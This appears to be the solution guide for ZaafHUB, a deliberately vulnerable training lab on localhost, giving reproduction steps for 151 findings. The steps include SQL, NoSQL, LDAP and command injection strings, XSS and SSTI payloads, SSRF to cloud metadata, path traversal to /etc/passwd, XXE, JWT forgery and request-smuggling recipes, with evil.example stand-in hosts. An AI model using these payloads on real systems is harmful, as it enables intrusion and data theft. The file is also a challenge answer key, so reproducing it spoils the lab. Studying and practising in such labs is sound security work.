# ZaafHUB solution guide

Complete reproduction notes for all 151 findings. Base URL: `http://127.0.0.1:8790`. Some requests need an `x-player` header to keep score; the browser handles that automatically.

> Spoilers. This file is the answer key, not the challenge board.

## Contents

- [SQL & NoSQL Injection](#sql-nosql-injection)
- [Cross-Site Scripting](#cross-site-scripting)
- [Command Injection & SSTI](#command-injection-ssti)
- [Authentication & Session](#authentication-session)
- [Access Control (IDOR/BOLA)](#access-control-idor-bola-)
- [Business Logic](#business-logic)
- [Files & Paths](#files-paths)
- [SSRF & Network](#ssrf-network)
- [API & GraphQL](#api-graphql)
- [Cache & HTTP](#cache-http)
- [Cryptography](#cryptography)
- [Deserialization](#deserialization)
- [Mobile](#mobile)
- [Information Disclosure](#information-disclosure)

## SQL & NoSQL Injection

| Finding                                                             | Difficulty | How to reproduce                                                                                                                                     |
| ------------------------------------------------------------------- | ---------- | ---------------------------------------------------------------------------------------------------------------------------------------------------- |
| `sqli-login-bypass` — Login as the administrator with SQL injection | Easy       | POST /api/auth/login with username "' OR 1=1--" and any password.                                                                                    |
| `sqli-union-search` — Extract a hidden row with UNION               | Medium     | GET /api/products?search=' UNION SELECT 999,'zh-sqli-union','ZH-SQLI-UNION','Leaked',1,1,'Injected row','flag'-- and look for the ZH-SQLI-UNION row. |
| `sqli-blind-boolean` — Confirm a true condition blindly             | Medium     | Compare GET /api/lookup?id=1 AND 1=1 with id=1 AND 1=2.                                                                                              |
| `sqli-error-based` — Leak the query through an error                | Easy       | POST /api/lookup with {"id":"1'"} and read the SQLite error.                                                                                         |
| `sqli-order-by` — Sort using a subquery                             | Hard       | GET /api/products?sort=(CASE WHEN 1=1 THEN name ELSE price END).                                                                                     |
| `sqli-stacked` — Change a price with stacked statements             | Hard       | POST /api/lookup with {"id":"1; UPDATE products SET price=1 WHERE id=1;--"}.                                                                         |
| `sqli-second-order` — Second-order SQL injection                    | Hard       | Register a nickname containing "x' UNION SELECT 1--", then open the profile.                                                                         |
| `sqli-time-based` — Blind time-based SQL injection                  | Expert     | GET /api/lookup?id=1 AND randomblob(100000) and compare response time.                                                                               |
| `nosql-login` — Bypass login with a NoSQL operator                  | Easy       | POST /api/nosql/login with {"username":{"$ne":null},"password":{"$ne":null}}.                                                                        |
| `nosql-operator-search` — Return every record with $gt              | Medium     | POST /api/nosql/search with {"price":{"$gt":0}}.                                                                                                     |
| `nosql-where-rce` — Execute JavaScript in $where                    | Hard       | POST /api/nosql/search with {"$where":"this.role === 'admin'"}.                                                                                      |
| `ldap-injection` — Enumerate users with an LDAP filter              | Medium     | GET /api/ldap?user=_)(uid=_ to widen the filter.                                                                                                     |
| `ldap-auth-bypass` — Bypass LDAP authentication                     | Hard       | POST /api/ldap/login with username _)(\|(uid=_ and any password.                                                                                     |

## Cross-Site Scripting

| Finding                                                    | Difficulty | How to reproduce                                                                          |
| ---------------------------------------------------------- | ---------- | ----------------------------------------------------------------------------------------- |
| `xss-reflected` — Reflected XSS in the search greeting     | Easy       | GET /api/xss/reflect?name=<script>alert(1)</script>.                                      |
| `xss-stored` — Stored XSS in product reviews               | Easy       | Post a product review containing <img src=x onerror=alert(1)>.                            |
| `xss-attribute` — Break out of an HTML attribute           | Medium     | GET /api/xss/attribute?cls=" onmouseover="alert(1).                                       |
| `xss-dom` — DOM XSS in the client search                   | Medium     | Storefront Search accepts <img src=x onerror=...> in q; the result header uses innerHTML. |
| `xss-filter-bypass` — Bypass the single-pass script filter | Medium     | GET /api/xss/filter?q=<scr<script>ipt>alert(1)</script>.                                  |
| `xss-markdown` — Markdown renderer allows raw HTML         | Medium     | Post a markdown review with raw HTML or [x](<javascript:alert(1)>).                       |
| `xss-svg-upload` — Upload an SVG that executes script      | Hard       | POST /api/upload/svg with content <svg onload=alert(1)></svg>.                            |
| `xss-header` — Reflect a payload into a response header    | Hard       | GET /api/xss/header?lang=<script>alert(1)</script> and read X-Language.                   |
| `xss-jsonp` — JSONP callback injection                     | Medium     | GET /api/xss/jsonp?callback=alert(1)//.                                                   |
| `xss-csp-bypass` — Execute inline script under the CSP     | Hard       | GET /api/xss/csp?payload=<img src=x onerror=alert(1)>.                                    |
| `xss-mxss` — Blind XSS in the moderation queue             | Expert     | Post a review containing fetch('/api/xss/mxss').                                          |
| `xss-cookie-theft` — Steal the non-HttpOnly flag cookie    | Hard       | Send document.cookie (including zh_flag) to POST /api/xss/beacon.                         |
| `xss-waf-bypass` — Bypass the alert/script WAF             | Expert     | GET /api/xss/waf?q=<svg onload=confirm(1)> avoids the script/alert blocklist.             |

## Command Injection & SSTI

| Finding                                                | Difficulty | How to reproduce                                                             |
| ------------------------------------------------------ | ---------- | ---------------------------------------------------------------------------- |
| `cmdi-ping` — Command injection in the ping tool       | Easy       | GET /api/ping?host=127.0.0.1; id.                                            |
| `cmdi-dns` — Command injection in DNS lookup           | Medium     | GET /api/dns?name=localhost; id.                                             |
| `cmdi-backup` — Command injection in the backup name   | Medium     | GET /api/backup?name=x; id.                                                  |
| `cmdi-blind` — Blind command injection with a callback | Hard       | GET /api/ping/blind?host=127.0.0.1; curl http://127.0.0.1:8790/api/hit/cmdi. |
| `ssti-basic` — Evaluate an arithmetic template         | Easy       | GET /api/ssti?name={{7*7}} returns 49.                                       |
| `ssti-ejs` — EJS-style expression injection            | Medium     | GET /api/ssti/ejs?name=<%= 7*7 %>.                                           |
| `ssti-rce` — Read the environment through SSTI         | Hard       | GET /api/ssti/rce?name=process.env.ZH_SSTI_FLAG.                             |
| `ssti-blind` — Blind SSTI data exfiltration            | Expert     | GET /api/ssti/blind?name=process.env.ZH_SSTI_FLAG.                           |
| `crlf-injection` — CRLF injection in the redirect      | Medium     | GET /api/redirect?url=/%0d%0aSet-Cookie:zh=1.                                |

## Authentication & Session

| Finding                                                      | Difficulty | How to reproduce                                                             |
| ------------------------------------------------------------ | ---------- | ---------------------------------------------------------------------------- |
| `default-credentials` — Log in with default credentials      | Easy       | Sign in as admin / admin.                                                    |
| `weak-password` — A user has a weak password                 | Easy       | Sign in as demo / password123.                                               |
| `user-enumeration` — Enumerate valid usernames               | Easy       | Compare login errors for demo (wrong password) and a missing user.           |
| `no-rate-limit` — Brute force without a rate limit           | Medium     | Send ten or more failed login attempts for the same user.                    |
| `session-fixation` — Fix the session id before login         | Medium     | Log in with a client-supplied sid; the server keeps it.                      |
| `cookie-no-httponly` — Session cookie is readable by script  | Easy       | Inspect Set-Cookie after login; sid has no HttpOnly.                         |
| `jwt-none` — Forge an unsigned JWT                           | Medium     | Send an unsigned JWT with {"alg":"none"} and role admin to /api/jwt/profile. |
| `jwt-weak-secret` — Crack the JWT signing secret             | Medium     | Sign an HS256 admin token with the secret zaafhub.                           |
| `jwt-kid-traversal` — JWT kid path traversal                 | Hard       | Use kid=/dev/null and sign with an empty secret.                             |
| `predictable-reset-token` — Predict the password-reset token | Hard       | Build base64url(user:current-minute) and POST /api/auth/reset/complete.      |
| `reset-host-header` — Poison the reset link with Host        | Hard       | Call /api/auth/reset/request with X-Forwarded-Host: evil.example.            |
| `2fa-bypass` — Bypass two-factor authentication              | Medium     | POST /api/auth/2fa with code 000000.                                         |
| `oauth-state-missing` — OAuth callback lacks state           | Medium     | Call /api/oauth/callback without a state parameter.                          |
| `oauth-open-redirect` — OAuth redirect_uri is unrestricted   | Easy       | Call /api/oauth/authorize?redirect_uri=https://evil.example.                 |
| `remember-me-forgery` — Forge the remember-me cookie         | Hard       | Send base64(admin:admin) as the remember cookie.                             |
| `logout-csrf` — Log out with a cross-site GET                | Easy       | GET /api/auth/logout with no CSRF token.                                     |
| `password-policy` — Register a one-character password        | Easy       | Register a new account with password 1.                                      |

## Access Control (IDOR/BOLA)

| Finding                                                    | Difficulty | How to reproduce                                                   |
| ---------------------------------------------------------- | ---------- | ------------------------------------------------------------------ |
| `idor-order` — Read another customer order                 | Easy       | GET /api/orders/1002 while signed in as demo.                      |
| `idor-invoice` — Download another customer invoice         | Medium     | GET /api/invoices/1002.                                            |
| `idor-profile` — Read another user profile                 | Easy       | GET /api/users/3.                                                  |
| `bola-mobile` — BOLA in the mobile API                     | Medium     | GET /api/mobile/orders/1003.                                       |
| `admin-forced-browsing` — Find the unlinked admin panel    | Easy       | Open /api/admin/panel; it is not linked in the UI.                 |
| `role-header-trust` — Trust the X-Role header              | Medium     | Send X-Role: admin to /api/admin/users.                            |
| `mass-assignment-role` — Become admin at registration      | Medium     | Register with {"role":"admin"}.                                    |
| `mass-assignment-profile` — Escalate with a profile update | Medium     | POST /api/profile with {"id":2,"isAdmin":true}.                    |
| `http-verb-tampering` — Override the HTTP method           | Hard       | POST /api/admin/users/2 with X-HTTP-Method-Override: DELETE.       |
| `path-traversal-admin` — Traverse into the admin route     | Hard       | Request /api/lab/admin/%2e%2e%2fadmin%2fpanel (or double-encoded). |
| `tenant-header` — Switch tenant with a header              | Expert     | Send X-Tenant: globex to /api/tenant/data.                         |

## Business Logic

| Finding                                             | Difficulty | How to reproduce                                                     |
| --------------------------------------------------- | ---------- | -------------------------------------------------------------------- |
| `price-tampering` — Set your own cart price         | Easy       | POST /api/shop/cart with {"id":2,"price":1}.                         |
| `negative-quantity` — Order a negative quantity     | Easy       | POST /api/shop/cart with {"id":1,"quantity":-1}.                     |
| `coupon-stacking` — Stack the same coupon           | Medium     | POST /api/shop/coupons with ["SAVE10","SAVE10"].                     |
| `race-condition` — Double-spend a gift card         | Hard       | Send two concurrent POST /api/shop/gift-card requests for GIFT-1001. |
| `refund-abuse` — Refund an order twice              | Medium     | POST /api/orders/1001/refund twice.                                  |
| `free-shipping-bypass` — Get free shipping          | Easy       | POST /api/shop/cart with shipping 0.                                 |
| `stock-bypass` — Buy more than the stock            | Medium     | POST /api/shop/cart with quantity 9999.                              |
| `currency-confusion` — Confuse the currency         | Hard       | POST /api/shop/checkout with currency JPY.                           |
| `client-total-trust` — Trust the client order total | Easy       | POST /api/shop/checkout with total 1.                                |
| `gift-card-bruteforce` — Guess a gift card number   | Hard       | POST /api/shop/gift-card with code GIFT-1002.                        |
| `rounding-abuse` — Abuse decimal rounding           | Expert     | POST /api/shop/checkout with quantity -0.01.                         |

## Files & Paths

| Finding                                                     | Difficulty | How to reproduce                                                |
| ----------------------------------------------------------- | ---------- | --------------------------------------------------------------- |
| `path-traversal` — Read /etc/passwd                         | Easy       | GET /api/files?name=../../../../etc/passwd.                     |
| `lfi` — Local file inclusion                                | Medium     | GET /api/include?page=../../etc/hostname.                       |
| `rfi` — Remote file inclusion                               | Hard       | GET /api/include?page=http://127.0.0.1:8790/api/health.         |
| `unrestricted-upload` — Upload an executable HTML file      | Easy       | POST /api/upload with a .html filename and HTML content.        |
| `zip-slip` — Escape the upload directory with a zip entry   | Hard       | POST /api/unzip with an entry named ../../escape.txt.           |
| `filename-injection` — Inject a header through the filename | Medium     | POST /api/upload with a CRLF in the filename.                   |
| `directory-listing` — Browse an open directory              | Easy       | GET /api/uploads.                                               |
| `git-exposure` — Read the exposed .git directory            | Medium     | GET /.git/HEAD.                                                 |
| `backup-exposure` — Find the site backup                    | Easy       | GET /backup.zip.                                                |
| `sourcemap-exposure` — Read the client source map           | Medium     | GET /assets/app.js.map.                                         |
| `log-poisoning` — Poison the access log                     | Hard       | Request a URL containing <script>, then read GET /logs/app.log. |

## SSRF & Network

| Finding                                              | Difficulty | How to reproduce                                                            |
| ---------------------------------------------------- | ---------- | --------------------------------------------------------------------------- |
| `ssrf-localhost` — Fetch localhost through the proxy | Easy       | GET /api/fetch?url=http://127.0.0.1:8790/api/health.                        |
| `ssrf-file` — Read a file with file://               | Medium     | GET /api/fetch?url=file:///etc/passwd.                                      |
| `ssrf-metadata` — Read cloud metadata                | Medium     | GET /api/fetch?url=http://169.254.169.254/latest/meta-data/.                |
| `ssrf-filter-bypass` — Bypass the SSRF blocklist     | Hard       | Use http://2130706433/ or http://0.0.0.0/ instead of 127.0.0.1.             |
| `ssrf-redirect` — Follow a redirect into the network | Hard       | Fetch /api/redirect-internal through /api/fetch.                            |
| `ssrf-gopher` — Speak gopher through SSRF            | Expert     | Fetch gopher://127.0.0.1:6379/_INFO.                                        |
| `blind-ssrf` — Blind SSRF callback                   | Hard       | Point /api/fetch at /api/hit/blind-ssrf.                                    |
| `xxe-file-read` — XXE file disclosure                | Medium     | POST XML with <!ENTITY f SYSTEM "file:///etc/passwd"> and use &f;.          |
| `xxe-ssrf` — XXE to SSRF                             | Hard       | POST XML with a SYSTEM entity pointing at http://127.0.0.1:8790/api/health. |

## API & GraphQL

| Finding                                                      | Difficulty | How to reproduce                                                         |
| ------------------------------------------------------------ | ---------- | ------------------------------------------------------------------------ |
| `graphql-introspection` — Introspect the GraphQL schema      | Easy       | POST /api/graphql with { __schema { types } }.                           |
| `graphql-idor` — Read another user through GraphQL           | Medium     | POST /api/graphql with { user(id: 2) { username role } }.                |
| `graphql-injection` — Inject into a GraphQL argument         | Hard       | Use user(id: "1 OR 1=1").                                                |
| `graphql-batching` — Brute force with batched queries        | Medium     | POST an array of GraphQL operations to /api/graphql.                     |
| `api-version-bypass` — Use the unprotected API version       | Medium     | GET /api/v2/admin; v2 forgot the auth check.                             |
| `api-key-in-query` — API key accepted in the URL             | Easy       | GET /api/api/ping?apiKey=zh_service_key_2026.                            |
| `api-key-in-js` — Find the API key in JavaScript             | Easy       | Read the service key from /lab/assets/client.js.                         |
| `swagger-exposure` — Open the Swagger document               | Easy       | GET /api/swagger.json.                                                   |
| `rate-limit-bypass` — Bypass throttling with X-Forwarded-For | Hard       | Rotate or reuse X-Forwarded-For over ten /api/rate-limit/login requests. |
| `http-parameter-pollution` — Pollute the role parameter      | Medium     | GET /api/role?role=user&role=admin.                                      |
| `content-type-confusion` — Send JSON as text/plain           | Medium     | POST JSON to /api/content-type with Content-Type: text/plain.            |

## Cache & HTTP

| Finding                                                          | Difficulty | How to reproduce                                                                  |
| ---------------------------------------------------------------- | ---------- | --------------------------------------------------------------------------------- |
| `cache-poisoning` — Poison the shared cache                      | Medium     | Cache /api/cache/page with X-Forwarded-Host: evil.example, then request it clean. |
| `cache-deception` — Trick the cache into storing an account page | Medium     | GET /api/cache/account.css; the account data is cached as CSS.                    |
| `cache-key-normalization` — Normalise into a private cache entry | Hard       | Use /api/lab/cache/norm/%2e%2e/admin or the double-encoded variant.               |
| `request-smuggling-clte` — CL.TE request smuggling               | Expert     | Send both Content-Length and Transfer-Encoding with X-Smuggled: 1.                |
| `request-smuggling-tecl` — TE.CL request smuggling               | Expert     | Send both headers with X-Smuggled: 2.                                             |
| `http-desync` — Desynchronise the connection pool                | Expert     | Send X-Desync: 1 with a conflicting body to /api/smuggle.                         |
| `open-redirect` — Open redirect after login                      | Easy       | GET /api/redirect?next=https://evil.example.                                      |
| `host-header-injection` — Inject a host into generated links     | Medium     | Send X-Forwarded-Host: evil.example to /api/link or the reset endpoint.           |
| `cors-misconfig` — Wildcard CORS with credentials                | Easy       | GET /api/cors with Origin: https://evil.example.                                  |
| `clickjacking` — Frame the checkout page                         | Easy       | Frame /api/clickjacking; no X-Frame-Options is sent.                              |
| `trace-method` — Enable TRACE                                    | Easy       | Send TRACE /api/trace.                                                            |
| `options-disclosure` — Discover dangerous methods                | Easy       | Send OPTIONS /api/admin/users and read Allow.                                     |

## Cryptography

| Finding                                      | Difficulty | How to reproduce                                                                     |
| -------------------------------------------- | ---------- | ------------------------------------------------------------------------------------ |
| `weak-hash-md5` — Find the MD5 password hash | Easy       | GET /api/crypto/users exposes unsalted MD5 hashes.                                   |
| `ecb-pattern` — Spot ECB block repetition    | Hard       | Encrypt 32 identical characters with /api/crypto/encrypt and compare 16-byte blocks. |
| `predictable-otp` — Predict the login OTP    | Medium     | Use 000000, or derive the code from the current minute.                              |
| `weak-prng` — Predict the next coupon        | Hard       | Compute the next LCG coupon and redeem it at /api/crypto/coupon/redeem.              |
| `base64-secret` — Decode the base64 secret   | Easy       | GET /api/crypto/secret and base64-decode the value.                                  |
| `hardcoded-key` — Find the hardcoded AES key | Medium     | The AES key zaafhub-lab-key! is in client.js and /api/crypto/aes.                    |
| `xor-cipher` — Break the single-byte XOR     | Hard       | XOR /api/crypto/xor output with the single byte 0x42.                                |

## Deserialization

| Finding                                                   | Difficulty | How to reproduce                                                         |
| --------------------------------------------------------- | ---------- | ------------------------------------------------------------------------ |
| `prototype-pollution` — Pollute Object.prototype          | Medium     | POST {"**proto**":{"polluted":"yes"}} to /api/deserialize/merge.         |
| `insecure-deserialization` — Run code with node-serialize | Hard       | POST a node-serialize _$$ND_FUNC$$_ function to /api/deserialize/node.   |
| `yaml-deserialization` — YAML !!js/function execution     | Hard       | POST a !!js/function scalar to /api/deserialize/yaml.                    |
| `php-object-injection` — PHP object injection             | Medium     | POST base64 of an O:... PHP serialized object.                           |
| `java-deserialization` — Java deserialization magic bytes | Expert     | POST base64 of a stream beginning rO0AB.                                 |
| `json-proto-rce` — Prototype chain to environment         | Expert     | POST JSON containing constructor.prototype.env to /api/deserialize/json. |

## Mobile

| Finding                                                      | Difficulty | How to reproduce                                           |
| ------------------------------------------------------------ | ---------- | ---------------------------------------------------------- |
| `mobile-hardcoded-secret` — Find the mobile API secret       | Easy       | GET /api/mobile/config; the API key is in the response.    |
| `mobile-bola` — Mobile BOLA invoice                          | Medium     | GET /api/mobile/invoices/1003.                             |
| `mobile-deeplink` — Hijack a mobile deep link                | Easy       | GET /api/mobile/deeplink?url=https://evil.example.         |
| `mobile-insecure-storage` — Leak a token from device storage | Medium     | GET /api/mobile/storage.                                   |
| `mobile-pinning-bypass` — Bypass certificate pinning         | Hard       | Send X-Pinning-Bypass: 1 to /api/mobile/pinning.           |
| `mobile-debug-logs` — Read mobile debug logs                 | Medium     | GET /api/mobile/logs.                                      |
| `mobile-exported-activity` — Launch the exported activity    | Medium     | GET /api/mobile/exported.                                  |
| `mobile-backup` — Read the mobile backup                     | Medium     | GET /api/mobile/backup.                                    |
| `mobile-webview-xss` — Execute script in the app WebView     | Hard       | GET /api/mobile/webview?html=<img src=x onerror=alert(1)>. |

## Information Disclosure

| Finding                                              | Difficulty | How to reproduce                                                   |
| ---------------------------------------------------- | ---------- | ------------------------------------------------------------------ |
| `html-comment-flag` — Read the HTML source comment   | Easy       | View source of /info/home (or the deployed index) for the comment. |
| `js-secret` — Find a secret in client JavaScript     | Easy       | Fetch /lab/assets/client.js.                                       |
| `env-file` — Download the .env file                  | Easy       | Fetch /.env.                                                       |
| `robots-disclosure` — Read robots.txt                | Easy       | Fetch /robots.txt.                                                 |
| `x-powered-by` — Identify the framework from headers | Easy       | Inspect X-Powered-By on any response or /info/headers.             |
| `server-banner` — Read the server banner             | Easy       | Inspect the Server header.                                         |
| `error-stack-trace` — Trigger a stack trace          | Easy       | GET /api/boom and read the stack.                                  |
| `debug-endpoint` — Open the debug endpoint           | Easy       | GET /api/debug.                                                    |
| `actuator-env` — Read the actuator environment       | Medium     | GET /api/actuator/env.                                             |
| `logs-exposed` — Read the application log            | Medium     | GET /logs/app.log.                                                 |
| `package-json` — Read package.json                   | Easy       | GET /package.json.                                                 |
| `internal-ip` — Leak the internal IP                 | Medium     | GET /api/health exposes interfaces and an internal IP.             |

## Notes

- The request-smuggling endpoints model a front-end/back-end disagreement; the `X-Smuggled` marker tells the lab which parser won.
- Upload endpoints use JSON (`name`, `content`) instead of multipart so every finding is easy to reproduce with curl.
- Flags are also accepted through the research desk in the web app or at `POST /api/challenges/:id/flag` with `{ "flag": "ZAF{...}" }`.
